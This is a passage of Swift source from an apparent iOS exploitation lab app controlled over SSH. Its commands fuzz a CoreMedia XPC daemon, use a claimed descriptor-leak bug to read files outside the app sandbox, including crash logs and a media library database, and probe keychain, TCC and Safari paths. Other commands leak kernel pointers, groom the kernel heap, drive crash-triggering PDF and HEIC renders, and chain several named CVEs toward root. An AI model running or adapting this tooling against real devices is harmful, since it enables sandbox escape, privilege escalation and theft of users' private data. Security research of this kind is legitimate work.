    /// kernel read. A candidate must still pass provenance and controlled
    /// read/write verification before any stage-C use.
    private func cmdIOSScan(args: [String]) -> String {
        let budget = min(max(Double(args.first ?? "20") ?? 20, 1), 120)
        let deadline = Date().addingTimeInterval(budget)
        var minSel = 0
        var maxSel = IOSurfaceRootTableA.rows.count - 1
        if args.count >= 3, let lo = Int(args[1]), let hi = Int(args[2]) {
            minSel = max(0, lo); maxSel = min(IOSurfaceRootTableA.rows.count - 1, hi)
        }
        guard minSel <= maxSel else { return "iosscan: invalid selector range\n" }
        var out = ["iosscan — bounded IOSurfaceRoot table-A kernel-pointer scan",
                   "  selectors=\(minSel)...\(maxSel) budget=\(budget)s",
                   "  oracle: KPTR is candidate-only; no dereference or write"]
        var answered = 0
        var candidates = 0
        for sel in minSel...maxSel {
            if Date() >= deadline { out.append("  budget exhausted at sel \(sel)"); break }
            let row = IOSurfaceRootTableA.rows[sel]
            let mode = row.async ? "async" : "sync"
            let block = cmdIOSCall(args: ["\(sel)", mode, "pin", "hex"])
            if let status = block.split(separator: "\n").first(where: { $0.contains("sel") && $0.contains("->") }) {
                answered += 1
                let kp = block.split(separator: "\n").first(where: { $0.contains("KPTR") })
                if let kp, !kp.contains("KPTR 0") { candidates += 1 }
                out.append("  sel \(sel) \(status.trimmingCharacters(in: .whitespaces))" +
                           (kp.map { " | \($0.trimmingCharacters(in: .whitespaces))" } ?? ""))
            }
        }
        out.append("  answered=\(answered) pointer-candidate-selectors=\(candidates)")
        out.append("  verdict: no kernel read/write claim; provenance gate remains CLOSED")
        return out.joined(separator: "\n") + "\n"
    }

    /// Batch IOSurfaceRoot calls using kernel table A (60 selectors, 24A446).
    private func cmdIOSPin(args: [String]) -> String {
        var budget = 20.0
        var work = args
        if work.count >= 3, let b = Double(work.last!), Int(work[work.count - 2]) != nil {
            budget = b
            work.removeLast()
        }
        let nums = work.compactMap { Int($0) }
        let deadline = Date().addingTimeInterval(budget)
        let minSel: Int
        let maxSel: Int
        if nums.count >= 2 {
            minSel = nums[0]
            maxSel = nums[1]
        } else if nums.count == 1 {
            minSel = nums[0]
            maxSel = nums[0]
        } else {
            minSel = 0
            maxSel = 59
        }
        var lines = ["iospin: table-A selectors \(minSel)...\(maxSel), \(budget)s budget"]
        guard minSel >= 0, maxSel < IOSurfaceRootTableA.rows.count, minSel <= maxSel else {
            return lines.joined(separator: "\n") + "\n  invalid selector range\n"
        }
        for sel in minSel...maxSel {
            guard Date() < deadline else {
                lines.append("  (budget hit at sel \(sel))")
                break
            }
            let row = IOSurfaceRootTableA.rows[sel]
            let st = iosResolvedStructIn(row.st, sel: sel)
            let sto = iosResolvedStructOut(row.sto)
            let mode = row.async ? "async" : "sync"
            let pinArgs = ["\(sel)", mode, "pin",
                           "si=\(row.si)", "st=\(st)", "so=\(row.so)", "sto=\(sto)"]
            let block = cmdIOSCall(args: pinArgs)
            if let last = block.split(separator: "\n").last(where: { $0.contains("sel") && $0.contains("->") }) {
                lines.append(String(format: "  sel %2d  si=%d st=%d so=%d sto=%d %@  %@",
                                    sel, row.si, st, row.so, sto, mode,
                                    last.trimmingCharacters(in: .whitespaces)))
            } else {
                lines.append("  sel \(sel): call failed to parse")
            }
        }
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - fdleak (CoreMedia bytestream XPC descriptor vending)
    //
    // CVE-2026-112706, as reported by the Cinder27 research set. The claim is
    // that `com.apple.coremedia.mediaplaybackd.bytestream.xpc` accepts a
    // client-chosen absolute path in the 'Curl' create message, opens it with the
    // daemon's own credentials, and vends the descriptor back. Reachability is
    // already confirmed: `svclookup` resolved that name to port 0x4527 with no
    // entitlement, while mediaplaybackd / videodecoderd / audiodecoderd /
    // mediatoolboxd / mediaserverd all refused. What is untested is the data path.
    //
    // The control matters more than the result: our own open() on the target is
    // denied (verified: EPERM on both the file and its directory), so a vended
    // descriptor is access we could not otherwise obtain — and if that control
    // ever succeeds, this measurement means nothing.
    // MARK: - cmop (map the CoreMedia bytestream daemon's opcode dispatch)
    //
    // FigXPCCreateBasicMessage's first argument is a 4CC message type, so that
    // field is a dispatch key into the daemon. 'Curl' is the create arm that
    // vends descriptors; the reference reports 'read'/'fdsc'/'getL' as sealed
    // (-16158). Everything else is unmapped, and mapping it is the point: another
    // arm could reach different paths, or a different capability entirely.
    //
    // Pass 4CCs as arguments, or no arguments for a curated list. 'zzzz' is the
    // baseline: its reply is what "unknown opcode" looks like, and any opcode
    // whose reply differs from it is one the daemon actually knows.
    // MARK: - cmsweep (exhaustive 4CC opcode enumeration)
    //
    // Unknown opcodes answer in ~0.1 ms with a uniform -16158, so the whole 4CC
    // space is enumerable in one sitting. Resumable: `cmsweep <secs> <startIndex>`
    // and it prints the next index. Defaults: 60 s from index 0.
    private func cmdCMSweep(args: [String]) -> String {
        let secs = Double(args.first ?? "60") ?? 60
        let start = args.count > 1 ? (Int(args[1]) ?? 0) : 0
        let path = "/private/var/mobile/Media/iTunes_Control/iTunes/MediaLibrary.sqlitedb"
        return CMFdLeak.sweep(from: start, seconds: secs, path: path)
            .joined(separator: "\n") + "\n"
    }

    // MARK: - writefile / pdfdraw
    //
    // writefile exists because there is no file-transfer channel into the app
    // container: it takes base64 and writes it, so a seed built on the host can be
    // tested on-device without reimplementing the builder in Swift.
    //
    // pdfdraw renders a PDF's page 1 in-process through CGPDFDocument, which is the
    // path that reaches _cg_shading_type5_draw. It journals before and after,
    // because if the draw crashes the process then the SSH output is lost with it —
    // the journal is what makes the result legible afterwards.
    private var docDir: String {
        FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first?.path
            ?? (NSHomeDirectory() + "/Documents")
    }

    /// readfile — base64-out counterpart of writefile: pulls binary artifacts
    /// (sweep read-backs, journals) out of the container without a shell.
    /// readfile <name> [offset] [len] — offset/len optional, len caps chunk size.
    private func cmdReadFile(args: [String]) -> String {
        guard let name = args.first else { return "usage: readfile <name> [offset] [len]\n" }
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        guard let fh = FileHandle(forReadingAtPath: path) else {
            return "readfile: no such file: \(name)\n"
        }
        defer { try? fh.close() }
        let offset = args.count > 1 ? (Int(args[1]) ?? 0) : 0
        if offset > 0 { try? fh.seek(toOffset: UInt64(offset)) }
        let data: Data
        if args.count > 2, let len = Int(args[2]), len > 0 {
            data = fh.readData(ofLength: len)
        } else {
            data = fh.readDataToEndOfFile()
        }
        return data.base64EncodedString() + "\n"
    }

    /// statfile — byte size of a Documents file (or absolute path). The
    /// shading journal is append-only and its dumps are up to ~40 KB, so the
    /// tail offset has to come from the file itself instead of a guess.
    private func cmdStatFile(args: [String]) -> String {
        guard let name = args.first else { return "usage: statfile <name>\n" }
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        guard let attrs = try? FileManager.default.attributesOfItem(atPath: path),
              let size = attrs[.size] as? Int else {
            return "statfile: no such file: \(name)\n"
        }
        return "size=\(size)\n"
    }

    private func cmdWriteFile(args: [String]) -> String {
        guard args.count >= 2 else { return "usage: writefile <name> <base64>\n" }
        let name = args[0]
        guard let data = Data(base64Encoded: args.dropFirst().joined()) else {
            return "writefile: bad base64\n"
        }
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        do {
            let url = URL(fileURLWithPath: path)
            try FileManager.default.createDirectory(at: url.deletingLastPathComponent(),
                                                      withIntermediateDirectories: true)
            try data.write(to: url)
            return "writefile: \(data.count) bytes -> \(path)\n"
        } catch {
            return "writefile: failed: \(error)\n"
        }
    }


    // MARK: - remote-test subcommands (driven by lab/spby_remote.py)

    /// decmpfs: (none) run the sweep | log [N] tail the journal |
    /// vectors list what loadVectors() sees. Lets the host-side driver run
    /// the whole experiment over SSH without devicectl.
    private func cmdDecmpfs(args: [String]) -> String {
        switch args.first {
        case "log":
            let n = args.count > 1 ? (Int(args[1]) ?? 40) : 40
            let path = docDir + "/decmpfs_results.log"
            guard let raw = try? String(contentsOfFile: path, encoding: .utf8) else {
                return "decmpfs log: no journal at \(path)\n"
            }
            let lines = raw.split(separator: "\n", omittingEmptySubsequences: true)
            return lines.suffix(n).joined(separator: "\n") + "\n"
        case "repeat":
            let n = args.count > 1 ? (Int(args[1]) ?? 10) : 10
            return DecmpfsSweep.repeatSweep(times: n,
                                            only: Array(args.dropFirst(2)))
                .joined(separator: "\n") + "\n"
        case "groom":
            let gn = args.count > 1 ? (Int(args[1]) ?? 3) : 3
            return DecmpfsSweep.groomSweep(times: gn)
                .joined(separator: "\n") + "\n"

        case "groom-ports":
            let gpn = args.count > 1 ? (Int(args[1]) ?? 3) : 3
            return DecmpfsSweep.groomPortsSweep(times: gpn)
                .joined(separator: "\n") + "\n"

        case "groom-pipe":
            let gpn = args.count > 1 ? (Int(args[1]) ?? 3) : 3
            return DecmpfsSweep.groomPipeSweep(times: gpn)
                .joined(separator: "\n") + "\n"

        case "groom-ool":
            let gon = args.count > 1 ? (Int(args[1]) ?? 3) : 3
            return DecmpfsSweep.groomOolSweep(times: gon)
                .joined(separator: "\n") + "\n"

        case "groom-isurf":
            let gsn = args.count > 1 ? (Int(args[1]) ?? 3) : 3
            let gsf = (args.count > 2 ? args[2] : "nofill") == "fill"
            return DecmpfsSweep.groomSurfaceSweep(times: gsn, fill: gsf)
                .joined(separator: "\n") + "\n"

        case "kptrswipe":
            return cmdKPtrSwipe(args: Array(args.dropFirst()))
        case "mapmem":
            return cmdMapMem(args: Array(args.dropFirst()))
        case "clcd2":
            return cmdCLCD2(args: Array(args.dropFirst()))
        case "anelb":
            return cmdANELB(args: Array(args.dropFirst()))

        case "vectors":
            let vecs = DecmpfsSweep.loadVectors()
            var s = "decmpfs vectors: \(vecs.count) loadable\n"
            for v in vecs {
                s += "  \(v.name): decmpfs=\(v.decmpfs.count)B rfork=\(v.rfork.count)B "
                    + "original=\(v.original.count)B baseline_valid=\(v.baselineValid)\n"
            }
            return s
        case "leak-summary":
            return DecmpfsSweep.leakSummaryFromJournal()
        default:
            return DecmpfsSweep.sweep().joined(separator: "\n") + "\n"
        }
    }

    /// append base64 data to a Documents-relative file, creating intermediate
    /// directories. Chunked remote pushes: first chunk via writefile, the
    /// rest via appendfile (writefile truncates and cannot mkdir).
    private func cmdAppendFile(args: [String]) -> String {
        guard args.count >= 2 else { return "usage: appendfile <name> <base64>\n" }
        let name = args[0]
        guard let data = Data(base64Encoded: args.dropFirst().joined()) else {
            return "appendfile: bad base64\n"
        }
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        let dir = (path as NSString).deletingLastPathComponent
        try? FileManager.default.createDirectory(atPath: dir,
                                                 withIntermediateDirectories: true)
        if FileManager.default.fileExists(atPath: path),
           let fh = FileHandle(forWritingAtPath: path) {
            defer { try? fh.close() }
            fh.seekToEndOfFile()
            fh.write(data)
            return "appendfile: +\(data.count) bytes -> \(path)\n"
        }
        do {
            try data.write(to: URL(fileURLWithPath: path))
            return "appendfile: \(data.count) bytes -> \(path) (created)\n"
        } catch {
            return "appendfile: failed: \(error)\n"
        }
    }

    private func pdfNote(_ journal: String, _ line: String) {
        let text = "\(Date()): \(line)\n"
        if let h = FileHandle(forWritingAtPath: journal) {
            h.seekToEndOfFile()
            h.write(Data(text.utf8))
            h.closeFile()
        } else {
            try? text.write(toFile: journal, atomically: true, encoding: .utf8)
        }
    }

    private func cmdPDFDraw(args: [String]) -> String {
        let name = args.first ?? "crash_shading_type5.pdf"
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        let journal = docDir + "/cg_journal.txt"
        let pid = ProcessInfo.processInfo.processIdentifier
        pdfNote(journal, "PRE  draw \(name) pid=\(pid)")

        guard let doc = CGPDFDocument(URL(fileURLWithPath: path) as CFURL),
              let page = doc.page(at: 1) else {
            pdfNote(journal, "FAIL open \(name)")
            return "pdfdraw: could not open \(path)\n"
        }
        guard let ctx = CGContext(data: nil, width: 200, height: 200, bitsPerComponent: 8,
                                  bytesPerRow: 0, space: CGColorSpaceCreateDeviceRGB(),
                                  bitmapInfo: CGImageAlphaInfo.premultipliedLast.rawValue) else {
            pdfNote(journal, "FAIL no-context")
            return "pdfdraw: no context\n"
        }
        ctx.drawPDFPage(page)
        pdfNote(journal, "POST draw \(name) SURVIVED")
        return "pdfdraw: draw returned — SURVIVED on this build (journal: \(journal))\n"
    }

    private func cmdDocDir(_ args: [String]) -> String {
        "container Documents: \(docDir)\njournal: \(docDir)/cg_journal.txt\n"
    }

    /// selfpath — print this process's own Bundle container path and the main
    /// slice's cryptid. An app can always read its own bundle, so this resolves
    /// the real Bundle container UUID (which differs from the Data UUID on some
    /// installs) and shows whether our own binary is FairPlay-ciphertext.
    private func cmdSelfPath(_ args: [String]) -> String {
        var s = "bundle:   \(Bundle.main.bundlePath)\n"
        s += "exec:     \(Bundle.main.executablePath ?? "?")\n"
        s += "data:     \(docDir)\n"
        if let exe = Bundle.main.executablePath {
            s += "cryptid:  \(SandboxMCM.cryptidLine(exe))\n"
        }
        return s
    }

    // MARK: - pdfpreview (out-of-process render test)
    //
    // The in-process draw crashes us, which proves the bug but is worthless for
    // escalation. The question that matters: when the SYSTEM renders the same PDF
    // (QuickLook preview), does the work happen in another process? If we present
    // the oracle and survive while the in-process draw kills us, the render is not
    // ours — and something else died instead.
    private final class QLSource: NSObject, QLPreviewControllerDataSource {
        let url: URL
        init(_ url: URL) { self.url = url }
        func numberOfPreviewItems(in controller: QLPreviewController) -> Int { 1 }
        func previewController(_ controller: QLPreviewController,
                               previewItemAt index: Int) -> QLPreviewItem { url as NSURL }
    }

    private func cmdPDFPreview(args: [String]) -> String {
        let name = args.first ?? "crash_shading_type5.pdf"
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        let journal = docDir + "/cg_journal.txt"
        guard FileManager.default.fileExists(atPath: path) else {
            return "pdfpreview: no such file \(path)\n"
        }
        let hold = Double(args.count > 1 ? (Double(args[1]) ?? 6) : 6)
        pdfNote(journal, "PRE  preview \(name)")

        let sem = DispatchSemaphore(value: 0)
        var status = "not-attempted"
        DispatchQueue.main.async {
            guard let scene = UIApplication.shared.connectedScenes.first as? UIWindowScene,
                  let win = scene.windows.first(where: { $0.isKeyWindow }) ?? scene.windows.first,
                  let root = win.rootViewController else {
                status = "no window"
                self.pdfNote(journal, "FAIL no window")
                sem.signal()
                return
            }
            let ql = QLPreviewController()
            let src = QLSource(URL(fileURLWithPath: path))
            ql.dataSource = src
            ql.currentPreviewItemIndex = 0
            // The data source is weak on QLPreviewController; keep it alive.
            objc_setAssociatedObject(ql, Unmanaged.passUnretained(src).toOpaque(),
                                     src, .OBJC_ASSOCIATION_RETAIN)
            root.present(ql, animated: false) {
                status = "presented"
                self.pdfNote(journal, "presented QLPreviewController")
                sem.signal()
            }
        }
        if sem.wait(timeout: .now() + 12) != .success {
            pdfNote(journal, "FAIL present timeout")
            return "pdfpreview: present timed out (\(status))\n"
        }
        if status != "presented" {
            return "pdfpreview: \(status)\n"
        }
        // Hold while the preview renders — that is when the shading is evaluated.
        Thread.sleep(forTimeInterval: hold)
        pdfNote(journal, "POST preview \(name) SURVIVED \(Int(hold))s")
        DispatchQueue.main.async {
            UIApplication.shared.connectedScenes
                .compactMap { $0 as? UIWindowScene }
                .flatMap { $0.windows }
                .first(where: { $0.isKeyWindow })?
                .rootViewController?.dismiss(animated: false)
        }
        return "pdfpreview: held \(Int(hold))s and SURVIVED — see \(journal)\n"
    }

    /// Present a file in QuickLook and hold while it renders. Extracted so the
    /// sweep can drive it repeatedly; returns false if the window never came up.
    private func presentPreview(path: String, hold: Double) -> Bool {
        let sem = DispatchSemaphore(value: 0)
        var presented = false
        DispatchQueue.main.async {
            guard let scene = UIApplication.shared.connectedScenes.first as? UIWindowScene,
                  let win = scene.windows.first(where: { $0.isKeyWindow }) ?? scene.windows.first,
                  let root = win.rootViewController else {
                sem.signal()
                return
            }
            let ql = QLPreviewController()
            let src = QLSource(URL(fileURLWithPath: path))
            ql.dataSource = src
            ql.currentPreviewItemIndex = 0
            objc_setAssociatedObject(ql, Unmanaged.passUnretained(src).toOpaque(),
                                     src, .OBJC_ASSOCIATION_RETAIN)
            root.present(ql, animated: false) {
                presented = true
                sem.signal()
            }
        }
        guard sem.wait(timeout: .now() + 12) == .success, presented else { return false }
        Thread.sleep(forTimeInterval: hold)
        DispatchQueue.main.async {
            UIApplication.shared.connectedScenes
                .compactMap { $0 as? UIWindowScene }
                .flatMap { $0.windows }
                .first(where: { $0.isKeyWindow })?
                .rootViewController?.dismiss(animated: false)
        }
        Thread.sleep(forTimeInterval: 0.8)
        return true
    }

    // MARK: - chain (S2b → S3/S4 → S2 verify — exploit_core.py CHAIN_LINKS)
    /// Streams each section over SSH as it finishes so a late lpheic crash still
    /// leaves earlier legs in the client buffer.
    private func cmdChain(args: [String]) {
        let mode = args.first ?? "quick"
        let skipHeic = mode == "quick-noheic" || mode == "noheic"
        let fullSweep = mode == "full"
        func say(_ text: String) {
            emit(text.hasSuffix("\n") ? text : text + "\n")
        }
        say("chain: linked primitive run (24A446) mode=\(mode)")
        say("  S2b LEAK  — decmpfs hostile read (CVE-2026-113910)")
        say("  S3+S4     — qltest shading oracle via fdleak CrashReporter (CVE-2026-112611)")
        say("  S2 CHECK  — fdleak MediaLibrary.sqlitedb control")
        say("  S5        — not in this command (no kernel write)")
        say("")
        if fullSweep {
            say("=== S2b decmpfs full sweep ===")
            DecmpfsSweep.sweep().forEach { say($0) }
        } else if mode == "full" || mode == "quick" || skipHeic {
            say("=== S2b decmpfs repeat 1 chunked-produce0-one ===")
            DecmpfsSweep.repeatSweep(times: 1, only: ["chunked-produce0-one"]).forEach { say($0) }
            say(DecmpfsSweep.leakSummaryFromJournal())
        } else {
            say("chain: unknown mode '\(mode)' (try quick|quick-noheic|full)")
            return
        }
        say("")
        say("=== S3+S4 qltest (Ping-2o shading + control) ===")
        say(cmdQLTest(args: ["crash_shading_type5.pdf", "control_shading_type5.pdf"]))
        say("=== S2 fdleak sanity (cross-sandbox read) ===")
        say(cmdFdLeak(args: [
            "/private/var/mobile/Media/iTunes_Control/iTunes/MediaLibrary.sqlitedb",
        ]))
        if skipHeic {
            say("")
            say("chain: skipped lpheic (112621 may SIGSEGV the app — run `lpheic` alone)")
        } else {
            say("")
            say("=== S4b lpheic (112621 in-process LP transcode) ===")
            say(cmdLPHeic(args: ["trigger_112621.heic"]))
        }
        say("")
        say("chain: done — compose S2b leak + S4 OOB does NOT yield uid 0;")
        say("       missing link = kernel write (SPTM §4E / stage C).")
    }

    private func cmdLPHeic(args: [String]) -> String {
        let name = args.first ?? "trigger_112621.heic"
        return LPHeicProbe.run(heicName: name).joined(separator: "\n") + "\n"
    }

    // MARK: - qltest (per-file attribution of system-renderer crashes)
    //
    // For each file: count QuickLookUIExtension crash reports, preview, count again.
    // The delta is attribution. This is the tool that turns "some preview crashed
    // something" into "THIS file crashed the extension", and it works for any
    // previewable type, not just PDF.
    //
    // A crash REPORT is only evidence for an escalation if its uid is privileged.
    // This reads each new report through the vended descriptor and extracts the
    // report's own `userID` + `procName`, so "something crashed" becomes "uid 0
    // crashed, here is the pulse", or refutes it.
    private func ipsIdentity(_ name: String) -> String {
        let path = "/private/var/mobile/Library/Logs/CrashReporter/" + name
        // Friendly process name from the filename (NAME-DATE-TIME[-N].ips).
        let base = name.replacingOccurrences(of: ".ips", with: "")
        let fname = base.split(separator: "-").dropLast(2).joined(separator: "-")
        let dump = CMFdLeak.readDump(path: path, limit: 400_000).joined(separator: "\n")
        func rex(_ pattern: String) -> String? {
            guard let re = try? NSRegularExpression(pattern: pattern) else { return nil }
            let ns = dump as NSString
            guard let m = re.firstMatch(in: dump, range: NSRange(location: 0, length: ns.length)),
                  m.numberOfRanges > 1 else { return nil }
            let r = m.range(at: 1)
            guard r.location != NSNotFound else { return nil }
            return ns.substring(with: r)
        }
        let uid = rex(#""userID"\s*:\s*(\d+)"#) ?? rex(#""userID"\s*:\s*"(\d+)"#) ?? "?"
        let proc = rex(#""procName"\s*:\s*"([^"]+)"#)
            ?? rex(#""name"\s*:\s*"([^"]+)"#) ?? String(fname)
        return "\(proc)(uid=\(uid))"
    }

    private func cmdQLTest(args: [String]) -> String {
        let files = args.isEmpty ? ["crash_shading_type5.pdf"] : args
        let hold = 4.0
        let crashDir = "/private/var/mobile/Library/Logs/CrashReporter"
        // Count EVERY new crash report, not just QuickLookUIExtension: an image
        // preview may die in a thumbnail or decode service instead, and counting
        // one process name would be blind to exactly the hits worth finding.
        func crashSet() -> Set<String> {
            Set(CMFdLeak.enumerateNames(path: crashDir, limit: 400)
                .filter { $0.hasSuffix(".ips") })
        }
        var out: [String] = ["qltest: \(files.count) file(s), hold \(Int(hold))s"]
        for name in files {
            let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
            guard FileManager.default.fileExists(atPath: path) else {
                out.append("  \(name): MISSING")
                continue
            }
            let before = crashSet()
            let ok = presentPreview(path: path, hold: hold)
            let after = crashSet()
            let new = after.subtracting(before)
            // Collapse the -N.0001/-N.0002 suffix noise: one crash produces several.
            let procs = Set(new.map { n -> String in
                let base = n.replacingOccurrences(of: ".ips", with: "")
                return base.split(separator: "-").dropLast(2).joined(separator: "-")
            })
            var detail = procs.isEmpty ? "" : "  crashed: " + procs.sorted().joined(separator: ", ")
            // Read each new report's own userID/procName: this is what turns a
            // crash into an ESCALATION signal (uid 0) or rules it out (uid 501).
            if !new.isEmpty {
                let idents = new.sorted().map { ipsIdentity($0) }
                detail += "\n      " + idents.joined(separator: "\n      ")
            }
            out.append("  \(String(format: "%-28@", name as NSString))"
                       + " new-crashes \(new.count)\(detail)"
                       + (ok ? "" : "  [present failed]"))
        }
        return out.joined(separator: "\n") + "\n"
    }

    // MARK: - cmkey (fuzz one opcode's message body)
    private func cmdCMKey(args: [String]) -> String {
        guard let first = args.first else { return "usage: cmkey <OPCODE>\n" }
        let path = "/private/var/mobile/Media/iTunes_Control/iTunes/MediaLibrary.sqlitedb"
        var v: UInt32 = 0
        for u in Array(first.utf8).prefix(4) { v = (v << 8) | UInt32(u) }
        return CMFdLeak.keyMatrix(opcodeName: first, cc: v, path: path)
            .joined(separator: "\n") + "\n"
    }

    /// cmraw [CCCC ...] — probe the daemon WITHOUT the memory-origin handshake.
    private func cmdCMRaw(args: [String]) -> String {
        let path = "/private/var/mobile/Media/iTunes_Control/iTunes/MediaLibrary.sqlitedb"
        func cc(_ s: String) -> UInt32 {
            var v: UInt32 = 0
            for u in Array(s.utf8).prefix(4) { v = (v << 8) | UInt32(u) }
            return v
        }
        let list = args.isEmpty ? ["Curl", "Cobj", "zzzz"] : args
        return CMFdLeak.rawProbe(opcodes: list.map { ($0, cc($0)) }, path: path)
            .joined(separator: "\n") + "\n"
    }

    private func cmdCMOp(args: [String]) -> String {
        let path = "/private/var/mobile/Media/iTunes_Control/iTunes/MediaLibrary.sqlitedb"
        func cc(_ s: String) -> UInt32 {
            var v: UInt32 = 0
            for u in Array(s.utf8).prefix(4) { v = (v << 8) | UInt32(u) }
            return v
        }
        let list: [String] = args.isEmpty
            ? ["Curl", "zzzz", "aaaa", "Read", "Writ", "Clos", "Stal", "Fdsc", "GetL",
               "Info", "Size", "Seek", "Stat", "Open", "Dele", "List", "Sync", "Flus",
               "Copy", "MapF", "Lock", "Touc", "Updt", "Purg"]
            : args
        let named = list.map { ($0, cc($0)) }
        return CMFdLeak.probeLoop(opcodes: named, path: path, timeout: 2)
            .joined(separator: "\n") + "\n"
    }

    private func cmdFdLeak(args: [String]) -> String {
        // `fdleak -w [DIR]` runs the write arm (create/write attempt against a
        // non-existent path in DIR). Everything else is the read/enumerate arm.
        if args.first == "-read" {
            guard args.count > 1 else { return "usage: fdleak -read <path> [maxBytes]\n" }
            let lim = args.count > 2 ? (Int(args[2]) ?? 4000) : 4000
            return CMFdLeak.readDump(path: args[1], limit: lim).joined(separator: "\n") + "\n"
        }
        if args.first == "-w" {
            let dir = args.count > 1
                ? args[1]
                : "/private/var/mobile/Media/iTunes_Control/iTunes"
            return CMFdLeak.writeArm(dir: dir).joined(separator: "\n") + "\n"
        }
        let target = args.first
            ?? "/private/var/mobile/Media/iTunes_Control/iTunes/MediaLibrary.sqlitedb"
        // Boundary probes: paths that must NOT be reachable. Two distinct server
        // codes disclose existence without granting access, so the negative
        // result is recorded rather than assumed.
        let boundary = [
            "/private/var/mobile/Library/TCC/TCC.db",
            "/private/var/Keychains/keychain-2.db",
            "/private/var/mobile/Library/Safari",
            "/private/var/mobile/Media/DCIM",
            "/private/var/mobile/Media/iTunes_Control/iTunes",
            "/nonexistent/cinder27-control",
        ]
        let probes = args.count > 1 ? Array(args.dropFirst()) : boundary
        return CMFdLeak.run(path: target, probes: probes).joined(separator: "\n") + "\n"
    }

    // MARK: - xpcsend (deliver a message to an arbitrary mach service)
    //
    // `svclookup` shows which root MachServices resolve in our namespace; that
    // is only *visibility*. This sends an actual dictionary and classifies the
    // reply, which is the half that decides whether the name is a real input
    // surface. Control = the bytestream service (known reachable). Usage:
    //   xpcsend <mach-service-name> [key=value ...]
    // Values parse as decimal/0x hex → uint64, otherwise a string.
    private func cmdXPCSend(args: [String]) -> String {
        guard let svc = args.first else {
            return "usage: xpcsend <mach-service> [key=value ...]\n"
        }
        var pairs: [(String, String)] = []
        for a in args.dropFirst() {
            if let eq = a.firstIndex(of: "=") {
                pairs.append((String(a[a.startIndex..<eq]),
                              String(a[a.index(after: eq)...])))
            } else {
                pairs.append((a, ""))
            }
        }
        return CMFdLeak.rawSend(service: svc, pairs: pairs).joined(separator: "\n") + "\n"
    }

    // MARK: - tsync (typed NSXPC reachability probe)
    //
    // clocksyncd exports an NSXPC protocol rather than a plain dictionary
    // protocol.  `xpcsend com.apple.timesync.manager` therefore only proves
    // that the endpoint exists; it cannot exercise the exported methods.  Keep
    // this first call read-only and bounded while we establish the exact
    // protocol/reply shape on the target build.
    private func cmdTimeSync(args: [String]) -> String {
        let service = args.first ?? "com.apple.timesync.manager"
        let options: UInt64 = args.dropFirst().contains("privileged") ? 0x1000 : 0
        // Foundation marks the Mach-service initializer unavailable to iOS at
        // compile time even though the implementation is present for the
        // system's own clients.  Invoke that existing initializer through the
        // ObjC runtime so this lab probe uses the same NSXPC path as clocksyncd
        // itself, without adding a private framework dependency.
        guard let msg = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "objc_msgSend") else {
            return "tsync: objc_msgSend unavailable\n"
        }
        let initSelector = sel_registerName("initWithMachServiceName:options:")
        guard NSXPCConnection.instancesRespond(to: initSelector) else {
            return "tsync: Mach-service initializer absent on this runtime\n"
        }
        typealias Alloc = @convention(c) (AnyObject, Selector) -> Unmanaged<AnyObject>
        typealias InitMach = @convention(c) (AnyObject, Selector, NSString, UInt64)
            -> Unmanaged<AnyObject>
        let alloc = unsafeBitCast(msg, to: Alloc.self)
        let send = unsafeBitCast(msg, to: InitMach.self)
        let allocated = alloc(NSXPCConnection.self, sel_registerName("alloc")).takeRetainedValue()
        guard let connection = send(allocated, initSelector, service as NSString, options)
            .takeRetainedValue() as? NSXPCConnection else {
            return "tsync: Mach-service initializer returned nil\n"
        }
        connection.remoteObjectInterface = NSXPCInterface(with: TimeSyncProbeProtocol.self)

        let sem = DispatchSemaphore(value: 0)
        let lock = NSLock()
        var lines = ["tsync: service=\(service)"]
        var finished = false
        func finish(_ line: String) {
            lock.lock()
            if !finished {
                finished = true
                lines.append("  \(line)")
                sem.signal()
            }
            lock.unlock()
        }

        connection.interruptionHandler = {
            finish("interrupted")
        }
        connection.invalidationHandler = {
            finish("invalidated")
        }
        connection.activate()

        let proxy = connection.remoteObjectProxyWithErrorHandler { error in
            finish("error=\(error.localizedDescription)")
        } as AnyObject
        typealias Reply = @convention(block) (Bool) -> Void
        typealias Call = @convention(c) (AnyObject, Selector, AnyObject) -> Void
        let call = unsafeBitCast(msg, to: Call.self)
        let reply: Reply = { available in
            finish("isMSGServiceAvailable=\(available)")
        }
        call(proxy, sel_registerName("isMSGServiceAvailable:"), reply as AnyObject)

        if sem.wait(timeout: .now() + 3.0) == .timedOut {
            finish("timeout")
        }
        // Do not call invalidate here.  On iOS 27.0.1 the private
        // Mach-service initializer returns a live object, but its public
        // teardown path dereferences state that is not owned by this client;
        // the observed result is a signal-11 in the helper after an otherwise
        // harmless timeout.  Let the short-lived command release the object.
        return lines.joined(separator: "\n") + "\n"
    }

    /// sbxread TOKEN PATH — consume a caller-supplied sandbox extension and
    /// read a bounded file beneath the granted path. This is intentionally a
    /// read-only inspection primitive for PlugInKit access grants.
    private func cmdSandboxRead(args: [String]) -> String {
        guard args.count >= 2 else {
            return "usage: sbxread TOKEN PATH\n"
        }
        let token = args[0]
        let path = args[1]
        guard let lib = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY),
              let consumeSym = dlsym(lib, "sandbox_extension_consume") else {
            return "sbxread: sandbox_extension_consume unavailable\n"
        }
        typealias Consume = @convention(c) (UnsafePointer<CChar>) -> Int32
        let consume = unsafeBitCast(consumeSym, to: Consume.self)
        let handle = token.withCString { consume($0) }
        guard handle >= 0 else {
            dlclose(lib)
            return "sbxread: consume failed handle=\(handle) errno=\(errno)\n"
        }
        defer {
            if let releaseSym = dlsym(lib, "sandbox_extension_release") {
                typealias Release = @convention(c) (Int32) -> Int32
                _ = unsafeBitCast(releaseSym, to: Release.self)(handle)
            }
            dlclose(lib)
        }
        let fd = open(path, O_RDONLY)
        guard fd >= 0 else {
            return "sbxread: consumed handle=\(handle), open failed errno=\(errno)\n"
        }
        defer { close(fd) }
        let maxBytes = 256 * 1024
        var data = Data()
        data.reserveCapacity(maxBytes)
        var buf = [UInt8](repeating: 0, count: 65536)
        while data.count < maxBytes {
            let want = min(buf.count, maxBytes - data.count)
            let n = read(fd, &buf, want)
